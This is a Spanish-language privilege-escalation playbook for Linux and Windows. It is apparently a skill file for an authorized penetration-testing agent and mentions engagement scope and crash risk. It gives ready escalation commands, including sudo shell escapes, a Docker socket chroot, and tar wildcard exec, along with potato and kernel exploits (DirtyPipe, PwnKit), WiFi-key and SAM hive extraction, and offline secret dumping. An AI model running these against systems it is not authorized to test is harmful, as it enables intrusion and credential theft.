# PRIVESC — Linux y Windows hasta root/SYSTEM

## Linux

### Coordenadas iniciales obligatorias
```bash
id; sudo -l; uname -a; cat /etc/os-release
ps aux --sort=-%cpu | head          # procesos de otros usuarios, ¿scripts tocables?
crontab -l; ls -la /etc/cron*; cat /etc/crontab
find / -perm -4000 -type f 2>/dev/null        # SUID
find / -writable -type d 2>/dev/null | grep -v proc
getcap -r / 2>/dev/null                       # capabilities (cap_setuid, cap_dac_read_search)
ss -tlnp                                      # servicios locales-only = sin auth habitualmente
```

### Orden de ataque por probabilidad
1. **`sudo -l`**: cada binario permitido se busca en GTFOBins (vim/find/tar/less/awk/env... casi todos escapan a shell como root: `sudo vim -c ':!sh'`). Wildcards en tar/cp → `--checkpoint=1 --checkpoint-action=exec=sh x.sh`.
2. **SUID/SIGID**: match contra GTFOBins. Trampas: SUID scripts que llaman comandos sin ruta absoluta → PATH poisoning (`export PATH=/tmp:$PATH`). Binario custom SUID desconocido → `strings`, `ltrace`, reversing (carga skill `reverse-engineering`).
3. **Cron** root sobre scripts escribibles o rutas inyectables; directorios del PATH débiles.
   - **TRAMPA cron dangling (típica de labs/snapshots clonados)**: la tarea apunta a un script AUSENTE (`cat: No such file or directory`) → no es vector explotable, documentar negative finding y seguir. Ejemplo real: `/root/lol.sh` referenciado cada 4 min pero inexistente.
4. **Credenciales tiradas**: `/etc/shadow` legible, `.env`, configs DB/web, historiales:
   `grep -riE "password|passw|pwd=" /home /opt /var/www 2>/dev/null` → reuso vía sudo/su/servicios.
   - **TRAMPA cloud-init (labs/snapshots)**: `/var/lib/cloud/instances/*/user-data.txt` puede contener un hash SHA-512 de una cuenta que YA NO EXISTE en `/etc/passwd` → no gastar tiempo crackeándola salvo que evidencie valor real. Ejemplo documentado: usuario `user` eliminado con hash residual.
5. **Servicios locales mal configurados**:
   - Docker socket accesible → `docker run -v /:/host alpine chroot /host sh` = root instantáneo.
   - MySQL/Postgres local: UDF/COPY FROM PROGRAM (contexto servicio), redis sin auth (`MODULE LOAD` RCE).
   - X11/VNC abiertos, sockets UNIX world-writable de procesos privilegiados.
6. **Kernel exploits** (último recurso; riesgo de crash — en producción solo con acuerdo):
   - DirtyPipe (5.8–5.16.11): sobrescribir binario SUID en page cache.
   - PwnKit CVE-2021-4034 (polkit pkexec SETEUID presente).
   - Confirmar versión exacta + condiciones previas ANTES de ejecutar PoC.

## Windows (usuario → SYSTEM)

```powershell
whoami /all; whoami /priv            # SEIMPERSONATE vale oro abajo
net localgroup administrators; systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
wmic qfe get HotFixID                # parches presentes → comparar con exploits de kernel conocidos
dir /a C:\ ; cmdkey /list            # credenciales guardadas
Get-Content (Get-PSReadLineOption).HistorySavePath    # historial PowerShell de todos los usuarios
```

Rutas por orden:
1. **Servicios**: `accesschk -uwcqv "Authenticated Users" *` (config cambiable); `sc qc SVC` con BINARY_PATH_NAME sin comillas + espacios → **Unquoted Path Attack**; permisos RW sobre el binario/ruta del servicio → hijack.
2. **AlwaysInstallElevated**: si ambas claves (HKLM+HKCU) = 1 → MSI maligno con msiexec = SYSTEM.
3. **SeImpersonate** (service accounts/iis/sql): familia potato — JuicyPotato (≤2016), PrintSpoofer/RoguePotato (2016-2019), GodPotato/JuicyPotatoNG (2022+) según build.
4. **Tareas programadas** modificables, DLL hijacking en binarios AUTO-elevados (prueba las 4 zonas de búsqueda de DLLs), PATH sin comillas heredado.
5. **Credenciales guardadas**: `runas /savecred`, DPAPI (Chrome, Credential Manager, WiFi: `netsh wlan show profile name=X key=clear`), archivos `unattend.xml`/`sysprep.xml`/`setup.cfg`.
6. **Kernel** último recurso: comparar HotFixID contra catalogue actual antes de elegir exploit.
7. **Contexto dominio**: complementar con ad-network.md — GPP cpassword legacy en XML viejos, paths locales hacia DA via BloodHound.

### WinRM NO es solo "credenciales" (lección Unclaimed, R10/R12)

WinRM (5985/5986) falla frecuentemente por **AUTORIZACIÓN** aunque la credencial sea válida (usuario fuera de Remote Management Users, PAM, etc.). Si `winrs`/WinRM da *access denied/unauthorized*:
1. NO iteres lanzadores ni variants de runas desde sesión de servicio (`CreateProcessWithLogonW` puede dar `0xC0000142` insalvable) — es rabbit-hole documentado, costó ~30 min reales.
2. Comprueba memberships del usuario: ¿**Backup Operators** / SeBackupPrivilege?
→ **SMB2 create-context BackupRequest + FILE_OPEN_FOR_BACKUP_INTENT (0x4000)**: puede permitir leer archivos que el servidor autorice a esa identidad mediante el contexto de backup; no garantiza acceso universal ni eleva por sí solo a shell. Antes de conectar, el asset comprueba el host contra el scope R33 del engagement: `resources/scripts/smb_backup_read.py`.
3. Alternativa clásica si hace falta más que leer: robo de SAM/SYSTEM/SECURITY por `reg save` remoto (sí permitted a Backup Operators vía regsvc en muchos setups) → secretsdump offline.
4. Otra lectura válida: la mejor "cadenas" aquí es CRED PRIVILEGIADA LECTURA ≠ SHELL; documenta qué se necesitaba realmente (¿flag? ¿hash? ¿datos?) y elige la técnica MÍNIMA que lo consigue.

## Anti-falso-positivo privesc
- Un PoC de privesc cuenta solo cuando el proceso resultante demuestra el nuevo contexto (`id`, `whoami`) con output pegado.
- Antes de ejecutar exploits de kernel en producción: evaluar riesgo de crash; documentarlo en el registro.
